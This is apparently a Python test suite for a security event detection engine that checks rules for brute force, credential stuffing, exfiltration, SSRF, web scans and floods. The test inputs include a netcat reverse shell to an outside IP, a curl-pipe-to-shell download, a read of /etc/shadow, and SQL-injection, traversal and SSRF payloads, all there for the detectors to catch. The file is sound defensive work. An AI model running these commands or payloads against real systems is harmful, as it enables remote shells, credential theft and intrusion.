import json
import time
from pathlib import Path
from processor.rule_engine import RuleEngine, detection_match, event_time, match
from processor.processor import EventProcessor
from processor.scorer import DummyScorer
from processor.features import build_features

RULES = Path(__file__).resolve().parents[1] / 'rules' / 'sigma'


def fired(engine, event, now, rule_id):
    return any(h.rule_id == rule_id for h in engine.evaluate(event, now=float(now)))


# --------------------------------------------------------------------------- existing rule tests

def test_brute_force_window():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'login', 'status': 'failure', 'ip': '10.0.0.1', 'user': 'alice'}
    for i in range(4):
        assert not e.evaluate(x, now=float(i))
    assert any(h.rule_id == 'brute_force' for h in e.evaluate(x, now=4))


def test_suspicious_login():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'login', 'status': 'failure', 'ip': '10.0.0.2', 'user': 'admin-user'}
    assert any(h.rule_id == 'suspicious_login' for h in e.evaluate(x, now=0))


def test_privilege_escalation():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'process_start', 'status': 'success', 'ip': '10.0.0.3', 'user': 'alice',
         'process': 'sudo systemctl restart nginx'}
    assert any(h.rule_id == 'privilege_escalation' for h in e.evaluate(x, now=0))


def test_suspicious_ip():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '203.0.113.10', 'user': '-', 'status': 'success'}
    assert any(h.rule_id == 'suspicious_ip' for h in e.evaluate(x, now=0))


def test_suspicious_ip_no_match():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '192.168.1.1', 'user': '-', 'status': 'success'}
    hits = e.evaluate(x, now=0)
    assert not any(h.rule_id == 'suspicious_ip' for h in hits)


# --------------------------------------------------------------------------- new rule tests

def test_web_scan_rule():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '10.0.0.50', 'user': '-', 'status': 'failure',
         'path': '/.env', 'http_status': 404}
    for i in range(9):
        hits = e.evaluate(x, now=float(i))
        assert not any(h.rule_id == 'web_scan' for h in hits)
    assert any(h.rule_id == 'web_scan' for h in e.evaluate(x, now=9))


def test_data_exfiltration_rule():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'data_transfer', 'ip': '10.0.0.60', 'user': 'admin2', 'status': 'success',
         'bytes_out': 200_000_000, 'host': 'web-01'}
    hits = e.evaluate(x, now=0)
    assert any(h.rule_id == 'data_exfiltration' for h in hits)


def test_data_exfiltration_no_match_small():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'data_transfer', 'ip': '10.0.0.60', 'user': 'alice', 'status': 'success',
         'bytes_out': 1_000, 'host': 'web-01'}
    hits = e.evaluate(x, now=0)
    assert not any(h.rule_id == 'data_exfiltration' for h in hits)


def test_credential_stuffing_window():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'login', 'status': 'failure', 'ip': '10.0.0.70'}
    for i in range(9):
        assert not fired(e, {**x, 'user': f'user{i}'}, i, 'credential_stuffing')
    assert not fired(e, {**x, 'user': '-'}, 9, 'credential_stuffing')  # unknown is not one more account
    assert fired(e, {**x, 'user': 'user9'}, 10, 'credential_stuffing')


def test_many_failures_on_one_account_are_brute_force_not_stuffing():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'login', 'status': 'failure', 'ip': '10.0.0.71', 'user': 'victim', 'host': 'web-01'}
    hits = {h.rule_id for i in range(100) for h in e.evaluate(x, now=i * 0.1)}
    assert hits == {'brute_force'}


def test_a_campaign_spread_over_many_addresses_is_caught():
    e = RuleEngine.from_directory(RULES)
    def attempt(i, host='web-01'):
        return {'event_type': 'login', 'status': 'failure', 'ip': f'10.1.0.{i}', 'user': f'user{i}', 'host': host}
    hits = [{h.rule_id for h in e.evaluate(attempt(i), now=float(i))} for i in range(20)]
    assert hits == [set()] * 19 + [{'distributed_stuffing'}]
    # The same twenty failures split between two hosts, or spread over ten minutes: nothing.
    e = RuleEngine.from_directory(RULES)
    assert not any(e.evaluate(attempt(i, f'web-0{i % 2}'), now=float(i)) for i in range(20))
    e = RuleEngine.from_directory(RULES)
    assert not any(e.evaluate(attempt(i), now=i * 30.0) for i in range(20))


def test_malicious_process_reverse_shell():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'process_start', 'ip': '10.0.0.80', 'user': 'admin1', 'status': 'success',
         'process': 'nc -e /bin/sh 194.36.190.20 4444'}
    hits = e.evaluate(x, now=0)
    assert any(h.rule_id == 'malicious_process' for h in hits)


def test_malicious_process_shadow_read():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'process_start', 'ip': '10.0.0.80', 'user': 'admin1', 'status': 'success',
         'process': 'cat /etc/shadow'}
    hits = e.evaluate(x, now=0)
    assert any(h.rule_id == 'malicious_process' for h in hits)


def test_malicious_process_curl_pipe():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'process_start', 'ip': '10.0.0.80', 'user': 'admin1', 'status': 'success',
         'process': 'curl http://185.220.101.7/x.sh | sh'}
    hits = e.evaluate(x, now=0)
    assert any(h.rule_id == 'malicious_process' for h in hits)


def test_http_flood_window():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '10.0.0.90', 'user': '-', 'status': 'success',
         'path': '/', 'http_status': 200}
    for i in range(199):
        e.evaluate(x, now=float(i * 0.1))
    hits = e.evaluate(x, now=19.9)
    assert any(h.rule_id == 'http_flood' for h in hits)


def _fired_by(paths, every):
    """The rules that one address sets off by asking for these paths, one every so many seconds."""
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '10.0.0.92', 'user': '-', 'status': 'success', 'http_status': 200}
    return {h.rule_id for i, path in enumerate(paths) for h in e.evaluate({**x, 'path': path}, now=i * every)}


def test_a_pages_pictures_and_scripts_are_not_excessive_requests():
    page = ['/', '/main.js', '/styles.css?v=3', '/media/font.woff2', '/api/Products'] + [f'/images/{i}.avif' for i in range(45)]
    assert _fired_by(page * 3, every=0.3) == set()  # 150 requests in 45 s, 6 of them for something


def test_a_hundred_real_requests_in_a_minute_are_excessive():
    assert _fired_by([f'/api/Products/{i}' for i in range(99)], every=0.3) == set()
    assert _fired_by([f'/api/Products/{i}' for i in range(100)], every=0.3) == {'excessive_requests'}


def test_a_file_name_elsewhere_in_the_address_does_not_hide_a_request():
    for path in ('/api/Users?x=.png', '/api/Users?next=/logo.png', '/logo.png/../api/Users', '/api/Users%2Epng', '/api/users.pngs'):
        assert _fired_by([path] * 100, every=0.3) >= {'excessive_requests'}, path


def test_a_flood_of_pictures_is_still_a_flood():
    assert _fired_by(['/images/logo.png'] * 200, every=0.1) == {'http_flood'}


# --------------------------------------------------------------------------- modifier unit tests

def test_modifier_equals():
    assert match('login', 'login', 'equals')
    assert not match('login', 'logout', 'equals')


def test_modifier_contains():
    assert match('admin-user', 'admin', 'contains')
    assert match('ADMIN-USER', 'admin', 'contains')
    assert not match('regular-user', 'admin', 'contains')


def test_modifier_startswith():
    assert match('/admin/login', '/admin', 'startswith')
    assert match('/ADMIN/login', '/admin', 'startswith')
    assert not match('/login/admin', '/admin', 'startswith')


def test_modifier_endswith():
    assert match('report.pdf', '.pdf', 'endswith')
    assert match('REPORT.PDF', '.pdf', 'endswith')
    assert not match('report.csv', '.pdf', 'endswith')


def test_modifier_gt():
    assert match(500, 400, 'gt')
    assert not match(400, 400, 'gt')
    assert not match(None, 400, 'gt')


def test_modifier_gte():
    assert match(500, 400, 'gte')
    assert match(400, 400, 'gte')
    assert not match(399, 400, 'gte')


def test_modifier_lt():
    assert match(200, 400, 'lt')
    assert not match(400, 400, 'lt')


def test_modifier_lte():
    assert match(200, 400, 'lte')
    assert match(400, 400, 'lte')
    assert not match(401, 400, 'lte')


def test_modifier_in():
    assert match('203.0.113.10', ['203.0.113.10', '198.51.100.23'], 'in')
    assert not match('192.168.1.1', ['203.0.113.10', '198.51.100.23'], 'in')


def test_modifier_regex():
    assert match('/.env', r'\.env', 'regex')
    assert match("/products?id=1' OR '1'='1", r"OR\s+'", 'regex')
    assert not match('/index.html', r'\.env', 'regex')


# --------------------------------------------------------------------------- condition: any tests

def test_condition_any():
    detection = {'event_type': 'login', 'status': 'failure'}
    event = {'event_type': 'login', 'status': 'success'}
    assert not detection_match(event, detection, 'all')
    assert detection_match(event, detection, 'any')


def test_condition_all():
    detection = {'event_type': 'login', 'status': 'failure'}
    event = {'event_type': 'login', 'status': 'failure'}
    assert detection_match(event, detection, 'all')


# --------------------------------------------------------------------------- enrichment contract

def test_enrichment_contract():
    raw = {'event_id': 'abc', 'event_ts': '2026-10-01T09:15:02.417Z', 'source': 'web',
           'user': '-', 'ip': '10.0.0.1', 'event_type': 'http_request', 'severity': 'medium',
           'status': 'success', 'host': 'web-01', 'bytes_out': 100, 'process': '',
           'method': 'GET', 'path': '/', 'http_status': 200, 'user_agent': 'test', 'response_ms': 12}
    enriched, hits = EventProcessor(RuleEngine([]), DummyScorer()).process(raw)
    assert hits == []
    assert 0 <= enriched['risk_score'] <= 1
    assert enriched['rule_hits'] == []
    assert isinstance(json.loads(enriched['features']), dict)
    assert 'processed_ts' in enriched


def test_enrichment_preserves_all_raw_fields():
    raw = {'event_id': 'xyz', 'event_ts': '2026-10-01T09:15:02.417Z', 'source': 'auth',
           'user': 'alice', 'ip': '10.0.0.1', 'event_type': 'login', 'severity': 'low',
           'status': 'failure', 'host': 'auth-01', 'bytes_out': 312, 'process': '',
           'method': 'POST', 'path': '/login', 'http_status': 401, 'user_agent': 'Mozilla/5.0',
           'response_ms': 161}
    enriched, _ = EventProcessor(RuleEngine([]), DummyScorer()).process(raw)
    for key in raw:
        assert enriched[key] == raw[key], f'raw field {key} was mutated'


# --------------------------------------------------------------------------- features tests

def test_features_sqli_detection():
    event = {'path': "/products?id=1' OR '1'='1", 'process': '', 'user_agent': '', 'status': 'success',
             'event_type': 'http_request', 'http_status': 200, 'response_ms': 10, 'bytes_out': 100,
             'method': 'GET', 'source': 'web'}
    f = build_features(event)
    assert f['path_has_sqli'] is True


def test_features_scanner_ua():
    event = {'path': '/', 'process': '', 'user_agent': 'sqlmap/1.7.2#stable', 'status': 'success',
             'event_type': 'http_request', 'http_status': 200, 'response_ms': 10, 'bytes_out': 100,
             'method': 'GET', 'source': 'web'}
    f = build_features(event)
    assert f['ua_is_scanner'] is True


def test_features_large_bytes():
    event = {'path': '/', 'process': '', 'user_agent': '', 'status': 'success',
             'event_type': 'data_transfer', 'http_status': 200, 'response_ms': 10,
             'bytes_out': 200_000_000, 'method': 'GET', 'source': 'web'}
    f = build_features(event)
    assert f['bytes_out_large'] is True
    assert f['is_data_transfer'] is True


# --------------------------------------------------------------------------- cooldown (one alert per window, not per event)

def test_a_flood_alerts_once_per_window_not_once_per_request():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '10.0.0.91', 'user': '-', 'status': 'success', 'path': '/', 'http_status': 200}
    fired = [i for i in range(1000) if any(h.rule_id == 'http_flood' for h in e.evaluate(x, now=i * 0.01))]
    assert len(fired) == 1  # 1,000 requests in 10 s: one http_flood alert, not 800
    window = next(r.timeframe for r in e.rules if r.id == 'http_flood')
    later = e.evaluate(x, now=fired[0] * 0.01 + window + 0.01)
    assert any(h.rule_id == 'http_flood' for h in later)  # still flooding a window later: alerts again


def test_cooldown_is_per_address():
    e = RuleEngine.from_directory(RULES)
    base = {'event_type': 'login', 'status': 'failure', 'user': 'alice'}
    for ip in ('10.0.0.1', '10.0.0.2'):
        hits = [e.evaluate({**base, 'ip': ip}, now=float(i)) for i in range(5)]
        assert any(h.rule_id == 'brute_force' for h in hits[-1])


def test_ssrf_rule():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '10.0.0.95', 'user': '-', 'status': 'success',
         'path': '/profile?url=http://169.254.169.254/latest/meta-data/', 'http_status': 200}
    hits = e.evaluate(x, now=0)
    assert any(h.rule_id == 'ssrf_metadata_probe' for h in hits)


def test_ssrf_rule_ignores_normal_paths():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'http_request', 'ip': '10.0.0.96', 'user': '-', 'status': 'success',
         'path': '/api/Products?q=apple', 'http_status': 200}
    assert not any(h.rule_id == 'ssrf_metadata_probe' for h in e.evaluate(x, now=0))


def test_regex_rules_ignore_case_and_url_encoding():
    """Path patterns match on the decoded, case-folded path (B9): encoded or lowercase keywords still match."""
    from processor.rule_engine import match
    pattern = r"(UNION|SELECT|169\.254\.169\.254)"
    assert match('/search?q=1 union select 1', pattern, 'regex')
    assert match('/search?q=1%20UNION%20SELECT%201', pattern, 'regex')
    assert match('/search?q=1%2520UNION%2520SELECT', pattern, 'regex')  # double-encoded
    assert match('/profile?url=http%3A%2F%2F169.254.169.254%2F', pattern, 'regex')
    assert not match('/api/Products?q=apple', pattern, 'regex')


# --------------------------------------------------------------------------- when it happened, not when we read it

def login_at(iso_ts):
    return {'event_type': 'login', 'status': 'failure', 'ip': '10.0.0.120', 'user': 'alice', 'event_ts': iso_ts}


def test_a_backlog_is_counted_by_event_time():
    """Read back to back, five failures an hour apart are not five in a minute; five in a minute are."""
    e = RuleEngine.from_directory(RULES)
    assert not any(e.evaluate(login_at(f'2026-10-01T{h:02d}:00:00.000Z')) for h in range(9, 14))
    e = RuleEngine.from_directory(RULES)
    hits = [e.evaluate(login_at(f'2026-10-01T09:00:{s:02d}.000Z')) for s in range(0, 50, 10)]
    assert [h.rule_id for h in hits[-1]] == ['brute_force'] and not any(hits[:-1])


def test_event_time_falls_back_to_the_clock():
    now = 1_800_000_000.0
    assert event_time({'event_ts': '2027-01-15T08:00:00Z'}, now) == now            # the same moment
    assert event_time({'event_ts': '2027-01-15T07:59:00'}, now) == now - 60         # no zone: UTC
    assert event_time({'event_ts': '2027-01-15T09:00:00Z'}, now) == now            # an hour ahead: a wrong clock
    assert event_time({}, now) == event_time({'event_ts': 'soon'}, now) == now


def test_late_events_count_a_little_late_and_not_at_all_when_too_old():
    e = RuleEngine.from_directory(RULES)
    x = {'event_type': 'login', 'status': 'failure', 'ip': '10.0.0.121', 'user': 'alice'}
    for t in (100, 101, 99, 20, 20, 20):  # 99 is late by 2 s; 20 is older than the whole window
        assert not e.evaluate(x, now=float(t))
    assert not e.evaluate(x, now=102.0)
    assert [h.rule_id for h in e.evaluate(x, now=103.0)] == ['brute_force']


def test_one_off_addresses_do_not_fill_the_memory():
    e = RuleEngine.from_directory(RULES)
    e.MAX_WINDOWS = 50
    for i in range(1000):
        e.evaluate({'event_type': 'http_request', 'ip': f'10.2.{i // 250}.{i % 250}', 'path': '/', 'status': 'success'}, now=float(i))
    assert len(e.windows) == 50
    assert all(len(w.seen) <= 200 for w in e.windows.values())


# --------------------------------------------------------------------------- ordinary pages are not attacks

def path_rule(rule_id):
    return next(r for r in RuleEngine.from_directory(RULES).rules if r.id == rule_id).detection['path|regex']


def test_web_scan_ignores_ordinary_words():
    pattern = path_rule('web_scan')
    for path in ('/blog/how-to-select-a-laptop', '/student-union/events', '/drop-off-points', '/sleep-better',
                 '/search?q=select', '/search?q=sleep+aid', '/files/a..b'):
        assert not match(path, pattern, 'regex'), path


def test_web_scan_still_catches_every_attack_in_the_labs_word_list():
    pattern = path_rule('web_scan')
    words = (RULES.parents[1] / 'lab/attacker/wordlists/paths.txt').read_text().split('\n')
    assert sum(match('/' + w, pattern, 'regex') for w in words if w) == 16
    for path in ('/s?q=1/**/UNION/**/ALL/**/SELECT/**/NULL', '/s?q=1)+AND+(SELECT+1)', '/s?q=1%2520union%2520select%25201',
                 '/s?q=SELECT+name+FROM+users', '/s?q=1;DROP+TABLE+users', '/x/..%2f..%2fetc'):
        assert match(path, pattern, 'regex'), path


def test_a_hostile_path_cannot_stall_the_path_rules():
    """The path is the attacker's text: a pattern that backtracks badly would stop the whole pipeline."""
    start = time.perf_counter()
    for evil in ('select/' * 1100, 'union/*' * 1100, 'select ' * 1100, '(' * 8000 + 'select', '/*' * 4000, 'sleep/*' * 1100):
        for rule_id in ('web_scan', 'ssrf_metadata_probe'):
            match('/?q=' + evil, path_rule(rule_id), 'regex')
    assert time.perf_counter() - start < 2


def test_ssrf_needs_a_url_not_just_the_word_localhost():
    pattern = path_rule('ssrf_metadata_probe')
    assert not match('/status?host=localhost', pattern, 'regex')
    for target in ('http://127.0.0.1:8080/actuator/env', 'http%3A%2F%2Flocalhost:3000/rest/admin', 'http://169.254.169.254/latest/'):
        assert match('/profile?url=' + target, pattern, 'regex'), target
